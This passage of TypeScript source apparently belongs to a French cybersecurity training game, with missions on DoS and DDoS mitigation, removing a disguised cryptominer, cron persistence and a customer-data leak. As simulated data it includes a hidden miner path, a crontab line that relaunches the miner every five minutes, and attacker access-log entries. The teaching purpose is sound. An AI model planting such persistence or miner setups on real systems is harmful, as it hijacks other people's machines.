      table: (w) => [['Alerte 3', ''], ['Quoi', 'connexion réussie, compte oda'], ['D’où', foes(w)[0]], ['Quand', '06:12']],
      among: verdict(2, 'Sans ordinateur, qui s’est connecté à sa place ?', 'La ligne dit Accepted : rien ne l’a arrêté.'),
      hints: ['Qui avait son mot de passe ?', 'Aucun échec avant : on le lui a volé.', 'Quelqu’un est entré avec son compte : attaque réussie.'],
    }),
    pick({
      say: 'Trois alertes, une seule personne pour les traiter : toi.',
      goal: 'Par laquelle commences-tu ?',
      among: [['La première arrivée', 'Timo a retrouvé son mot de passe. Pendant ce temps, l’intrus travaille.'], ['Le scan de ports', 'Le pare-feu s’en occupe. Tu le noteras plus tard.'], ['Le compte d’Oda', null]],
      hints: ['Laquelle fait des dégâts en ce moment ?', 'L’ordre d’arrivée ne compte pas.', 'Quelqu’un est dedans : on verrouille le compte d’Oda d’abord.'],
    }),
  ],
  recap: [
    { term: 'Faux positif', text: 'l’alerte sonne, mais tout va bien' },
    { term: 'Contexte', text: 'qui, d’où, quand, et que dit le planning ?' },
    { term: 'Priorité', text: 'ce qui est déjà entré passe d’abord' },
  ],
  practice: 'sudo journalctl -u ssh --since today',
  demos: [demo(1405, () => [
    { say: 'Une alerte n’est qu’une question. Celle-ci : Nina, connectée tard, depuis Internet.', table: [['Alerte', ''], ['Quoi', 'connexion réussie, compte nina'], ['D’où', '203.0.113.88'], ['Quand', '22:40']] },
    { say: 'D’abord le journal. Un essai, une réussite : personne n’a deviné.', cmd: `sudo grep '203.0.113.88' ${AUTH}`, mark: 'Accepted password for nina' },
    { say: 'Ensuite le contexte. Nina travaille-t-elle ce soir ?', cmd: 'cat ~/planning.txt', mark: 'de garde chez elle le 12 au soir' },
    { say: 'Tout s’explique : [faux positif]. Je le note, et je passe à la suivante.' },
    { say: 'Trois verdicts possibles. Ici, une erreur coûte 5 XP : lis avant de juger. À toi.', table: [['Verdict', 'Quand ?'], ['Fausse alerte', 'tout s’explique'], ['Attaque bloquée', 'essayé, arrêté'], ['Attaque réussie', 'il est passé']], front: 'terminal' },
  ], { seat: 'serveur', setup: inbox })],
}

const CONF = '/etc/nginx/nginx.conf'
/** Les visites normales : quelques personnes, une page à la fois. */
const visitors = (w: World, start: number, n: number): Hit[] => {
  const d = dice(w)
  const people = [151, 152, 153].map((i) => inside(w, i)).concat('203.0.113.41', '203.0.113.57')
  return Array.from({ length: n }, (_, i) => [start + i * d(3, 9), people[d(0, 4)]!, ['/', '/', '/horaires.html', '/favicon.ico'][d(0, 3)]!, 200, 400 + d(0, 900)])
}
const flooded = night((m, w) => {
  guarded(m)
  const d = dice(w)
  const n = d(150, 210)
  web(m, ...visitors(w, at(13, 58), 24), ...Array.from({ length: n }, (_, i): Hit => [at(14, 2, 11) + Math.floor((i / n) * 4), foes(w)[0], '/', i < 40 ? 200 : 503, i < 40 ? 612 : 190, 'python-requests/2.31']))
})
const seconds = (m: Machine) => top(linesOf(m, WEB).map((l) => l.split(' ')[3]!))
export const vague: Mission = {
  id: 'vague',
  title: 'Le site est à genoux',
  xp: 140,
  server: true,
  build: (seed) => {
    const w = office(seed)
    w.net.flood = { from: [foes(w)[0]], rate: 900 }
    return w
  },
  setup: flooded,
  steps: [
    find({
      seat: 'poste',
      say: 'Le téléphone sonne sans arrêt : les clients ne voient plus le site.',
      goal: 'Vérifie toi-même : `curl -I http://serveur.quai9.lan`. Quel code reçois-tu ?',
      hints: ['curl -I n’affiche que l’en-tête de la réponse.', 'Un nombre de trois chiffres, sur la première ligne.', `Tape \`curl -I ${SITE}\` : c’est 503.`],
      solve: () => [`curl -I ${SITE}`],
      value: () => ['503'],
      wrong: 'Trois chiffres, juste après HTTP/1.1.',
    }),
    find({
      seat: 'serveur',
      say: '503 : le serveur est débordé. Par qui ? Dans `access.log`, chaque visite commence par son adresse.',
      goal: 'Quelle adresse revient le plus ? Même recette qu’avec les connexions.',
      hints: ['L’adresse est la première colonne : $1.', 'awk, puis sort, uniq -c, et sort -rn.', `Tape \`awk '{print $1}' ${WEB} | sort | uniq -c | sort -rn\`.`],
      solve: () => [`awk '{print $1}' ${WEB} | sort | uniq -c | sort -rn`],
      value: (w) => foes(w)[0],
      wrong: 'La première ligne après sort -rn : recopie l’adresse.',
    }),
    find({
      seat: 'serveur',
      say: 'Beaucoup de visites, est-ce une attaque ? Regarde le rythme. L’heure est la colonne 4.',
      goal: 'Combien de visites dans la seconde la plus chargée ?',
      hints: ['La même recette, avec $4 au lieu de $1.', 'Le nombre est au début de la première ligne.', `Tape \`awk '{print $4}' ${WEB} | sort | uniq -c | sort -rn | head -n 3\`.`],
      solve: () => [`awk '{print $4}' ${WEB} | sort | uniq -c | sort -rn | head -n 3`],
      value: (w) => String(seconds(server(w))[0]?.[1] ?? 0),
      wrong: 'Compte les lignes qui ont la même heure, à la seconde : colonne 4.',
    }),
    pick({
      say: 'Une personne clique une fois par seconde. Pas cinquante.',
      goal: 'Une seule machine noie le site sous les demandes. Comment appelle-t-on ça ?',
      among: [['DoS', null], ['DDoS', 'Le premier D veut dire distribué : des milliers de machines. Ici, une seule.'], ['Force brute', 'Elle ne devine rien : elle occupe toutes les places.']],
      hints: ['Denial of Service : le service est refusé à tous.', 'Une seule source, donc un seul D.', '[DoS] : une machine. DDoS : des milliers.'],
    }),
    act({
      seat: 'serveur',
      say: 'Une seule adresse : le pare-feu suffit.',
      goal: 'Bloque-la avec ufw, avant les autres règles.',
      hints: ['Comme pour la force brute.', 'insert 1, puis deny from.', 'Tape `sudo ufw insert 1 deny from <adresse>`.'],
      solve: (w) => [`sudo ufw insert 1 deny from ${foes(w)[0]}`],
      done: (_, w) => (!allowed(server(w), me(w), 80) ? 'Les visiteurs ne passent plus : retire cette règle avec sudo ufw delete 1.' : !allowed(server(w), foes(w)[0], 80) ? null : hasRule(server(w), foes(w)[0]) ? lockOut : ''),
    }),
    act({
      seat: 'poste',
      say: 'Ses demandes tombent à la porte. Le site respire-t-il ?',
      goal: 'Refais le même `curl` depuis ton poste.',
      hints: ['Flèche du haut : la commande revient.', 'Tu attends un 200.', `Tape \`curl -I ${SITE}\`.`],
      solve: () => [`curl -I ${SITE}`],
      done: (a) => (shown(a, '200 OK') ? null : shown(a, '503') ? 'Toujours débordé : l’attaquant passe encore.' : ''),
    }),
  ],
  recap: [
    { term: 'DoS', text: 'noyer un service pour que personne n’entre' },
    { term: 'access.log', text: 'une ligne par visite' },
    { term: 'Le rythme', text: 'trahit la machine' },
  ],
  practice: 'awk \'{print $1}\' /var/log/nginx/access.log | sort | uniq -c | sort -rn | head',
  demos: [demo(1406, () => [
    { say: 'Une adresse visite beaucoup le site. Attaque, ou client curieux ?', cmd: `awk '{print $1}' ${WEB} | sort | uniq -c | sort -rn`, mark: '203.0.113.70' },
    { say: 'Je lis ses lignes. Elle demande une page différente toutes les dix secondes.', cmd: `grep '203.0.113.70' ${WEB} | tail -n 3`, mark: 'PhareBot' },
    { say: 'Et le rythme ? Je compte les lignes qui ont la même heure, colonne 4.', cmd: `awk '{print $4}' ${WEB} | sort | uniq -c | sort -rn | head -n 2` },
    { say: 'Une ou deux par seconde au plus : le robot d’un moteur de recherche. Je le laisse passer.' },
    { say: 'Le nombre ne suffit pas. Regarde toujours le rythme, et ce qui est demandé. À toi.', table: [['Signe', 'Normal', 'Attaque'], ['Rythme', '1 par seconde', '50 par seconde'], ['Pages', 'variées', 'toujours la même']], front: 'terminal' },
  ], { seat: 'serveur', setup: onServer((m, w) => web(m, ...visitors(w, at(10, 0), 14), ...Array.from({ length: 30 }, (_, i): Hit => [at(10, 0) + i * 10, '203.0.113.70', `/page-${i + 1}.html`, 200, 900, 'PhareBot/1.0']))) })],
}

const nginxConf = (open: boolean, end = ';') => `user www-data;
events {
    worker_connections 768;
}
http {
    # Un compteur par adresse : dix demandes par seconde.
    ${open ? '' : '# '}limit_req_zone $binary_remote_addr zone=tourniquet:10m rate=10r/s;

    server {
        listen 80;
        root /var/www/html;
        # On applique le compteur ; vingt demandes peuvent arriver d'un coup.
        ${open ? '' : '# '}limit_req zone=tourniquet burst=20 nodelay${end}
    }
}
`
const bots = (w: World) => { const d = dice(w); const from = d(10, 60); return Array.from({ length: 45 }, (_, i) => `198.51.100.${from + i * 4}`) }
const drowned = night((m, w) => {
  guarded(m)
  const d = dice(w)
  put(m, CONF, nginxConf(false), 'root')
  web(m, ...visitors(w, at(15, 20), 16), ...Array.from({ length: 225 }, (_, i): Hit => [at(15, 24, 2) + Math.floor(i / 60), bots(w)[(i * 7 + d(0, 3)) % 45]!, '/', 503, 190, 'Mozilla/5.0']))
})
export const tourniquet: Mission = {
  id: 'tourniquet',
  title: 'Un tourniquet à l’entrée',
  xp: 170,
  server: true,
  build: (seed) => {
    const w = office(seed)
    w.net.flood = { from: bots(w), rate: 30 }
    return w
  },
  setup: drowned,
  steps: [
    find({
      seat: 'serveur',
      say: 'Le site retombe. Cette fois, aucune adresse ne domine : ils sont venus en nombre.',
      goal: 'Combien d’adresses différentes ? `awk \'{print $1}\' /var/log/nginx/access.log | sort -u | wc -l`',
      hints: ['sort -u ne garde qu’un exemplaire de chaque.', 'wc -l compte les lignes.', 'Tape la commande, et recopie le nombre.'],
      solve: () => [`awk '{print $1}' ${WEB} | sort -u | wc -l`],
      value: (w) => String(new Set(linesOf(server(w), WEB).map((l) => l.split(' ')[0])).size),
      wrong: 'Recopie le nombre affiché par wc -l.',
    }),
    pick({
      say: 'Des dizaines de machines piratées, ensemble : c’est un [DDoS].',
      goal: 'Que faire sans fermer la porte aux vrais visiteurs ?',
      among: [['Bloquer chaque adresse à la main', 'Elles changeront dans une heure.'], ['Fermer le port 80', 'Alors l’attaquant a gagné : plus personne n’entre.'], ['Limiter le rythme de chacun', null]],
      hints: ['Qu’est-ce qui distingue un robot d’une personne ?', 'Le rythme, tu l’as mesuré.', 'Chacun peut entrer, mais pas trop vite : un tourniquet.'],
    }),
    act({
      seat: 'serveur',
      say: 'nginx sait compter les demandes. J’ai préparé deux lignes, encore en commentaire.',
      goal: 'Retire leur # dans `sudo nano /etc/nginx/nginx.conf`, puis enregistre.',
      hints: ['# met une ligne en sommeil. Laisse celui des phrases en français.', 'Les deux lignes commencent par limit_req.', 'Efface le # devant limit_req_zone et devant limit_req, puis Ctrl+O.'],
      solve: () => [`sudo nano ${CONF}`, { path: CONF, edit: () => nginxConf(true) }],
      done: (a, w) => {
        const text = readRoot(server(w), CONF)
        const [zone, use] = [/^\s*limit_req_zone\s/m.test(text), /^\s*limit_req\s/m.test(text)]
        return zone && use ? null : a.cmd ? '' : zone ? 'Le compteur existe, mais rien ne l’utilise : réveille aussi la ligne limit_req zone.' : use ? 'nginx doit d’abord créer le compteur : réveille aussi limit_req_zone.' : 'Les deux lignes dorment encore derrière leur #.'
      },
    }),
    act({
      seat: 'serveur',
      say: 'Une faute dans ce fichier, et le site ne redémarre plus. On vérifie avant, toujours.',
      goal: 'Lance `sudo nginx -t`, puis recharge : `sudo systemctl reload nginx`.',
      hints: ['test is successful : tu peux continuer.', 'reload relit le fichier sans couper les visiteurs.', 'Tape `sudo nginx -t`, puis `sudo systemctl reload nginx`.'],
      solve: () => ['sudo nginx -t', 'sudo systemctl reload nginx'],
      done: (a, w) => (limitOf(server(w)) ? null : a.cmd.includes('systemctl') ? 'nginx tourne sans limite : relis tes deux lignes.' : ''),
    }),
    find({
      seat: 'poste',
      say: 'Teste ton tourniquet. `ab` envoie beaucoup de demandes d’un coup. Jamais sur le site d’un autre.',
      goal: '`ab -n 100 -c 10 http://serveur.quai9.lan/` : combien sont refusées ?',
      hints: ['100 demandes, 10 à la fois.', 'Non-2xx : les réponses qui ne sont pas un succès.', 'Lance la commande, et recopie le nombre après Non-2xx responses.'],
      solve: () => [`ab -n 100 -c 10 ${SITE}/`],
      value: (w) => String(100 - passing(server(w), 100, 100 / 460)),
      wrong: 'Le nombre après Non-2xx responses.',
    }),
    pick({
      say: 'Une page demande souvent trente fichiers d’un coup : images, styles, polices.',
      goal: 'Et si tu mettais une limite d’une demande par seconde ?',
      among: [['Le site serait mieux protégé', 'De tout le monde, y compris des clients.'], ['Les vrais visiteurs verraient des erreurs', null], ['Rien ne changerait', 'Trente fichiers à une demande par seconde : la page mettrait trente secondes.']],
      hints: ['Compte : trente fichiers, une seconde chacun.', 'Une défense trop stricte devient une panne.', 'Trop bas, tu bloques les gens. On choisit un seuil, puis on l’observe.'],
    }),
  ],
  recap: [
    { term: 'DDoS', text: 'des milliers de machines en même temps' },
    { term: 'limit_req', text: 'un rythme maximum par adresse' },
    { term: 'nginx -t', text: 'vérifier avant de recharger' },
  ],
  practice: 'sudo nginx -t && sudo systemctl reload nginx',
  demos: [demo(1407, () => [
    { say: 'nginx lit ses réglages ici. Deux lignes suffisent pour limiter le rythme.', cmd: `cat ${CONF}`, mark: 'limit_req_zone $binary_remote_addr' },
    { say: 'La première crée un compteur par adresse. La seconde l’utilise.', table: [['Morceau', 'Sens'], ['$binary_remote_addr', 'par adresse'], ['zone=tourniquet:10m', 'son nom, sa mémoire'], ['rate=10r/s', '10 par seconde'], ['burst=20', '20 d’avance']], front: 'terminal' },
    { say: 'Ici, elles sont actives. Avant de recharger, je vérifie.', cmd: 'sudo nginx -t', fails: true, mark: 'is not terminated by ";"' },
    { say: 'Une erreur, avec le numéro de la ligne : il manque un point-virgule. Je corrige.', cmd: `sudo nano ${CONF}`, edit: { path: CONF, content: nginxConf(true) } },
    { say: 'Cette fois, tout est bon. Sans ce test, le site serait tombé.', cmd: 'sudo nginx -t', mark: 'test is successful' },
    { say: 'reload relit le fichier sans couper personne. À toi.', cmd: 'sudo systemctl reload nginx' },
  ], { seat: 'serveur', setup: onServer((m) => put(m, CONF, nginxConf(true, ''), 'root')) })],
}

const MINER = '/tmp/.cache/kworkerd'
const CRON = '/var/spool/cron/crontabs/www-data'
const TASK = `*/5 * * * * ${MINER} >/dev/null 2>&1\n`
const miner = (w: World): Proc => ({ pid: 2000 + dice(w)(120, 870), user: 'www-data', cpu: 97.3, mem: 4.1, cmd: `${MINER} --threads 8`, to: `${foes(w)[0]}:3333` })
const infect = (m: Machine, w: World, more: Partial<Proc> = {}) => {
  put(m, MINER, `\x7fELF\x02\x01\x01 kworkerd ${foes(w)[0]}:3333\n`, 'www-data', 0o755)
  m.procs!.push({ ...miner(w), ...more })
}
const mining = (m: Machine) => processes(m).find((p) => p.cmd.startsWith(MINER))
export const chauffe: Mission = {
  id: 'chauffe',
  title: 'La machine qui chauffe',
  xp: 140,
  server: true,
  build: (seed) => office(seed),
  setup: night((m, w) => { guarded(m); infect(m, w) }),
  steps: [
    find({
      seat: 'serveur',
      say: 'Le ventilateur du serveur hurle, comme le PC de Marc un jour. Même réflexe : `ps aux`.',
      goal: 'Quel est le numéro (PID) de celui qui dévore le processeur ?',
      hints: ['La colonne %CPU dit qui travaille le plus.', 'Le PID est la deuxième colonne.', 'Tape `ps aux`, et trouve la ligne à 97.3.'],
      solve: () => ['ps aux'],
      value: (w) => String(miner(w).pid),
      wrong: 'Sur la ligne où %CPU dépasse 90, la deuxième colonne.',
    }),
    find({
      seat: 'serveur',
      say: 'Son nom imite kworker, un vrai morceau de Linux. Son adresse le trahit.',
      goal: 'Dans quel dossier se cache-t-il ?',
      hints: ['Lis la dernière colonne, COMMAND.', 'Un dossier dont le nom commence par un point est caché.', 'C’est /tmp/.cache.'],
      value: () => ['/tmp/.cache', '/tmp/.cache/', 'tmp/.cache', '.cache', MINER],
      wrong: 'Dernière colonne : tout ce qui précède le nom du programme.',
    }),
    find({
      seat: 'serveur',
      say: 'Un vrai programme vit dans /usr. Celui-ci parle-t-il à quelqu’un ?',
      goal: '`sudo ss -tnp` montre les conversations. À quelle adresse est-il connecté ?',
      hints: ['ESTAB : une conversation en cours.', 'Peer Address : la machine d’en face.', 'Tape `sudo ss -tnp` : c’est l’adresse avant :3333.'],
      solve: () => ['sudo ss -tnp'],
      value: (w) => [foes(w)[0], `${foes(w)[0]}:3333`],
      wrong: 'Colonne Peer Address, sur la ligne ESTAB.',
    }),
    pick({
      say: 'Processeur à fond, connexion permanente, aucun fichier touché.',
      goal: 'Que fait ce programme ?',
      among: [['Il chiffre tes fichiers', 'Un rançongiciel laisse des fichiers illisibles. Ici, rien n’a bougé.'], ['Il fabrique de la cryptomonnaie', null], ['Il met le serveur à jour', 'Une mise à jour ne se cache pas dans /tmp.']],
      hints: ['Il utilise ta puissance de calcul. Pour qui ?', 'Ton électricité, son argent.', 'Un [cryptomineur] : il calcule, l’attaquant encaisse.'],
    }),
    act({
      seat: 'serveur',
      say: 'Avant de l’arrêter, relève son empreinte : elle permettra de le reconnaître ailleurs.',
      goal: 'Calcule-la : `sha256sum /tmp/.cache/kworkerd`.',
      hints: ['Le même fichier a la même empreinte partout dans le monde.', 'Des sites comme VirusTotal comparent ces empreintes.', `Tape \`sha256sum ${MINER}\`.`],
      solve: () => [`sha256sum ${MINER}`],
      done: (a, w) => (shown(a, sha256(readRoot(server(w), MINER))) ? null : has(server(w), MINER) ? '' : 'Le fichier n’est plus là : impossible de l’identifier. Recommence le niveau.'),
    }),
    act({
      seat: 'serveur',
      say: 'Sa carte d’identité est notée. Maintenant, arrête-le.',
      goal: 'Utilise kill avec son PID.',
      hints: ['Il appartient à www-data : il te faut sudo.', 'Le PID, tu l’as trouvé tout à l’heure.', 'Tape `sudo kill <PID>`.'],
      solve: (w) => [`sudo kill ${miner(w).pid}`],
      done: (_, w) => (mining(server(w)) ? '' : null),
    }),
    act({
      seat: 'serveur',
      say: 'Arrêté. Mais son fichier attend toujours, prêt à repartir.',
      goal: 'Supprime le dossier `/tmp/.cache` et son contenu.',
      hints: ['rm efface pour de bon. Relis avant d’appuyer sur Entrée.', '-r pour un dossier entier.', 'Tape `sudo rm -r /tmp/.cache`.'],
      solve: () => ['sudo rm -r /tmp/.cache'],
      done: (_, w) => (has(server(w), MINER) ? '' : null),
    }),
  ],
  recap: [
    { term: 'ps aux', text: 'tout ce qui tourne' },
    { term: 'ss -tnp', text: 'qui parle à qui' },
    { term: 'L’ordre', text: 'identifier, arrêter, effacer' },
  ],
  practice: 'ps aux --sort=-%cpu | head -n 5',
  demos: [demo(1408, () => [
    { say: 'Le serveur est lent ce matin. Je regarde ce qui tourne.', cmd: 'ps aux', mark: '/usr/bin/tar -czf /srv/sauvegarde.tar.gz /srv/partage' },
    { say: 'tar prend 61 % du processeur. Suspect ? Je me pose trois questions.', table: [['Question', 'tar'], ['Quel dossier ?', '/usr/bin'], ['Quel compte ?', 'root'], ['Que fait-il ?', 'une sauvegarde']], front: 'terminal' },
    { say: 'Quatrième question : parle-t-il à quelqu’un ? Aucune conversation.', cmd: 'sudo ss -tnp' },
    { say: 'C’est la sauvegarde du matin. Je la laisse finir : arrêter un programme normal casse des choses.' },
    { say: 'Un programme dans /tmp, un nom qui imite Linux, une adresse inconnue : là, je m’inquiéterais. À toi.' },
  ], { seat: 'serveur', setup: onServer((m) => { m.procs!.push({ pid: 1873, user: 'root', cpu: 61.4, mem: 1.2, cmd: '/usr/bin/tar -czf /srv/sauvegarde.tar.gz /srv/partage' }) }) })],
}

export const revient: Mission = {
  id: 'revient',
  title: 'Il revient toujours',
  xp: 160,
  server: true,
  build: (seed) => office(seed),
  setup: night((m, w) => {
    guarded(m)
    put(m, CRON, TASK, 'www-data', 0o600)
    infect(m, w, { from: CRON })
  }),
  steps: [
    act({
      seat: 'serveur',
      say: 'Le même mineur, sur le même serveur. Quelqu’un l’a réinstallé cette nuit.',
      goal: 'Trouve son PID avec `ps aux`, puis arrête-le.',
      hints: ['La ligne à 97 % de processeur.', 'kill, avec sudo et son PID.', 'Tape `ps aux`, puis `sudo kill <PID>`.'],
      solve: (w) => ['ps aux', `sudo kill ${miner(w).pid}`],
      done: (_, w) => (mining(server(w)) ? '' : null),
    }),
    find({
      seat: 'serveur',
      say: 'C’était trop facile. Va te servir un café, et regarde encore.',
      goal: '`ps aux` : quel est son nouveau PID ?',
      hints: ['Il est revenu, avec un autre numéro.', 'Toujours la ligne à 97 %.', 'Tape `ps aux`, et lis la deuxième colonne.'],
      solve: () => ['ps aux'],
      value: (w) => String(mining(server(w))?.pid ?? ''),
      wrong: 'Relance ps aux : le PID a changé.',
    }),
    find({
      seat: 'serveur',
      say: 'Quelque chose le relance. Sous Linux, [cron] lance des commandes à heure fixe.',
      goal: 'Lis les tâches de www-data : `sudo crontab -l -u www-data`. Toutes les combien de minutes ?',
      hints: ['Le premier des cinq signes parle des minutes.', '*/5 : toutes les cinq minutes. * : à chaque fois.', 'Toutes les 5 minutes.'],
      table: () => [['Position', 'Sens'], ['1', 'minute'], ['2', 'heure'], ['3', 'jour du mois'], ['4', 'mois'], ['5', 'jour de la semaine']],
      solve: () => ['sudo crontab -l -u www-data'],
      value: () => ['5', 'cinq', '*/5', '5 minutes', 'toutes les 5 minutes', 'toutes les cinq minutes', '5 min'],
      wrong: 'Le premier signe est */5. Que vient après la barre ?',
    }),
    pick({
      say: 'Cette tâche appartient à www-data, le compte de nginx.',
      goal: 'Par où l’attaquant est-il sans doute entré ?',
      among: [['Par SSH', 'www-data n’a pas le droit d’ouvrir un terminal : regarde /etc/passwd.'], ['Par le site web', null], ['Par une clé USB', 'Il aurait plutôt le compte de la personne assise devant.']],
      hints: ['Que fait www-data, d’habitude ?', 'Un programme piraté donne son propre compte à l’attaquant.', 'www-data fait tourner le site : la faille est là.'],
    }),
    act({
      seat: 'serveur',
      say: 'Tant que la tâche existe, tu perds ton temps. D’abord la cause, ensuite le programme.',
      goal: 'Supprime les tâches de www-data, puis arrête le mineur.',
      hints: ['crontab -l affiche. crontab -r supprime.', 'N’oublie pas -u www-data, ni le nouveau PID.', 'Tape `sudo crontab -r -u www-data`, puis `sudo kill <PID>`.'],
      solve: (w) => ['sudo crontab -r -u www-data', `sudo kill ${mining(server(w))?.pid}`],
      done: (a, w) => {
        const m = server(w)
        const task = readRoot(m, CRON).split('\n').some((l) => l.includes(MINER) && !l.trim().startsWith('#'))
        // Arrêté trop tôt, il est revenu juste avant que la tâche disparaisse.
        if (mining(m)) return !task && a.cmd.includes('crontab') && a.machine.history.slice(-4, -1).some((h) => /\bkill\b/.test(h)) ? 'La tâche a disparu, mais il était déjà revenu. Relis son PID avec ps aux.' : ''
        return task ? (/\bkill\b/.test(a.cmd) ? 'Il reviendra dans cinq minutes : la tâche est toujours là.' : '') : null
      },
    }),
    act({
      seat: 'serveur',
      say: 'Vérifie, comme si tu n’y croyais pas.',
      goal: 'Relance `ps aux`. Il ne doit plus être là.',
      hints: ['Cherche un programme à 97 %.', 'S’il n’y en a plus, c’est gagné.', 'Tape `ps aux`.'],
      solve: () => ['ps aux'],
      done: (a) => (/\bps\b/.test(a.cmd) && !shown(a, MINER) ? null : ''),
    }),
    pick({
      say: 'Un attaquant prépare toujours son retour. On appelle ça la [persistance].',
      goal: 'Où pourrait-il aussi se cacher ?',
      among: [['Dans la corbeille', 'Rien ne démarre depuis une corbeille.'], ['Dans authorized_keys', null], ['Dans access.log', 'Un journal raconte, il ne lance rien.']],
      hints: ['Cherche ce qui ouvre une porte, ou se lance tout seul.', 'Une clé de trop, et il rentre sans mot de passe.', 'authorized_keys : sa clé SSH y attendrait son retour.'],
    }),
  ],
  recap: [
    { term: 'cron', text: 'lance des commandes à heure fixe' },
    { term: 'Persistance', text: 'tout ce qui permet de revenir' },
    { term: 'L’ordre', text: 'd’abord la cause, ensuite le programme' },
  ],
  practice: 'sudo ls /etc/cron.d /var/spool/cron/crontabs',
  demos: [demo(1409, () => [
    { say: 'cron est l’horloge du serveur : il lance des commandes à heure fixe. Voici celles de root.', cmd: 'sudo crontab -l', mark: '0 2 * * * /usr/local/bin/sauvegarde' },
    { say: 'Cinq signes, puis la commande. Je lis de gauche à droite : minute 0, heure 2.', table: [['Signe', 'Sens'], ['0', 'minute 0'], ['2', 'à 2 h'], ['*', 'chaque jour'], ['*', 'chaque mois'], ['*', 'toute la semaine']], front: 'terminal' },
    { say: 'Donc chaque nuit à 2 h. Le nom est clair, et le programme est à sa place.', cmd: 'ls -l /usr/local/bin/sauvegarde', mark: 'root' },
    { say: 'Chaque compte a sa propre liste. Celle d’admin est vide.', cmd: 'crontab -l', fails: true, mark: 'no crontab for admin' },
    { say: 'Une tâche inconnue, un programme dans /tmp : là, il faudrait agir. À toi.' },
  ], { seat: 'serveur', setup: onServer((m) => {
    put(m, '/var/spool/cron/crontabs/root', '0 2 * * * /usr/local/bin/sauvegarde\n', 'root', 0o600)
    put(m, '/usr/local/bin/sauvegarde', '#!/bin/bash\ntar -czf /srv/sauvegarde.tar.gz /srv/partage\n', 'root', 0o755)
  }) })],
}

const EXPORT = '/var/www/html/clients.csv'
const LEAK = `${SITE}/clients.csv`
const FIRST = ['Alma', 'Basile', 'Cléo', 'Diane', 'Élias', 'Fanny', 'Gaspard', 'Hana', 'Ilyes', 'Jade']
const LAST = ['Arnal', 'Berthe', 'Cazal', 'Duverne', 'Escot', 'Fabre', 'Guérin']
/** Combien de clients dans le fichier : tiré au sort, le même où qu'on le range ensuite. */
const clients = (w: World) => dice(w)(180, 420)
const leaking = night((m, w) => {
  guarded(m)
  const d = dice(w)
  const n = clients(w)
  // 06 39 98 : numéros réservés à la fiction, ils n'appellent personne.
  const rows = Array.from({ length: n }, (_, i) => `${LAST[i % 7]};${FIRST[i % 10]};client${i + 1}@mail.example;06 39 98 ${String(d(0, 99)).padStart(2, '0')} ${String(i % 100).padStart(2, '0')}`)
  put(m, EXPORT, `nom;prenom;mail;telephone\n${rows.join('\n')}\n`, 'admin')
  put(m, '/var/www/html/horaires.html', '<h1>Horaires</h1><p>Du lundi au vendredi, 7 h à 19 h.</p>\n', 'admin')
  const size = new TextEncoder().encode(readRoot(m, EXPORT)).length
  web(m, ...visitors(w, at(9, 2), 30), [at(3, 20, 7), foes(w)[1], '/', 200, 612, 'curl/8.5.0'], [at(3, 20, 31), foes(w)[1], '/sauvegarde.zip', 404, 162, 'curl/8.5.0'], [at(3, 20, 44), foes(w)[1], '/clients.zip', 404, 162, 'curl/8.5.0'], [at(3, 21, 2), foes(w)[1], '/clients.csv', 200, size, 'curl/8.5.0'])
})
export const fuite: Mission = {
  id: 'fuite',
  title: 'Ce qui est sorti',
  xp: 160,
  server: true,
  build: (seed) => office(seed),
  setup: leaking,
  steps: [
    find({
      seat: 'serveur',
      say: 'Des clients reçoivent des appels d’escrocs qui savent tout d’eux. Quelque chose est sorti.',
      goal: 'Dans `access.log`, la colonne 10 est la taille envoyée. Quelle page est la plus lourde ?',
      hints: ['awk peut garder deux colonnes : la taille, puis la page.', 'La page est la colonne 7. Ensuite, sort -rn.', `Tape \`awk '{print $10, $7}' ${WEB} | sort -rn | head -n 3\`.`],
      solve: () => [`awk '{print $10, $7}' ${WEB} | sort -rn | head -n 3`],
      value: () => ['/clients.csv', 'clients.csv'],
      wrong: 'Trie par taille, la plus grande en haut : la page est juste à côté.',
    }),
    find({
      seat: 'serveur',
      say: 'Un fichier de clients, en libre accès sur le site. Qui l’a pris ?',
      goal: 'Trouve l’adresse avec grep, dans le même journal.',
      hints: ['Cherche le nom du fichier.', 'L’adresse est au début de la ligne.', `Tape \`grep 'clients.csv' ${WEB}\`.`],
      solve: () => [`grep 'clients.csv' ${WEB}`],
      value: (w) => foes(w)[1],
      wrong: 'Cherche clients.csv dans access.log : l’adresse ouvre la ligne.',
    }),
    find({
      seat: 'serveur',
      say: 'Trois heures du matin, avec curl : pas un client. Et combien de personnes dans ce fichier ?',
      goal: 'Chaque ligne a un seul @ : `grep -c \'@\' /var/www/html/clients.csv`',
      hints: ['La première ligne nomme les colonnes : elle n’a pas de @.', 'grep -c compte les lignes trouvées.', 'Tape la commande, puis recopie le nombre.'],
      solve: () => [`grep -c '@' ${EXPORT}`],
      value: (w) => String(clients(w)),
      wrong: 'Recopie le nombre affiché par grep -c.',
    }),
    act({
      seat: 'serveur',
      say: 'Tout ce qui est dans `/var/www/html` est public. Ce fichier n’a rien à y faire.',
      goal: 'Déplace-le dans `/root`, où personne d’autre n’entre.',
      hints: ['mv déplace. Il faut sudo pour écrire dans /root.', 'mv, le fichier, puis le dossier d’arrivée.', `Tape \`sudo mv ${EXPORT} /root/\`.`],
      solve: () => [`sudo mv ${EXPORT} /root/`],
      done: (_, w) => (request(w.net, 'phare', LEAK).status === 200 ? '' : null),
    }),
    act({
      seat: 'poste',
      say: 'Vérifie comme l’aurait fait l’intrus.',
      goal: 'Demande encore la page : `curl -I http://serveur.quai9.lan/clients.csv`.',
      hints: ['Depuis ton poste, pas depuis le serveur.', 'Tu ne dois plus recevoir 200.', `Tape \`curl -I ${LEAK}\`.`],
      solve: () => [`curl -I ${LEAK}`],
      done: (a) => (a.cmd.includes('clients.csv') && (shown(a, '404') || shown(a, '403')) ? null : ''),
    }),
    pick({
      say: 'La fuite est bouchée, mais les données sont dehors. En Europe, la loi impose une suite.',
      goal: 'Que doit faire l’entreprise ?',
      among: [['Réparer, et ne rien dire', 'Cacher une fuite est puni. Et les clients ne pourraient pas se méfier.'], ['Prévenir la CNIL sous 72 heures', null], ['Attendre une plainte', 'Le délai court dès que l’entreprise sait.']],
      hints: ['Une autorité protège les données personnelles en France.', 'Le [RGPD] fixe un délai, en heures.', 'CNIL, 72 heures. Et prévenir les clients si le risque est élevé.'],
    }),
  ],
  recap: [
    { term: 'Exfiltration', text: 'des données sorties sans permission' },
    { term: '/var/www/html', text: 'tout ce qui s’y trouve est public' },
    { term: '72 heures', text: 'pour prévenir la CNIL' },
  ],
  practice: 'sudo find /var/www -type f \\( -name "*.csv" -o -name "*.sql" -o -name "*.zip" \\)',
  demos: [demo(1410, () => [
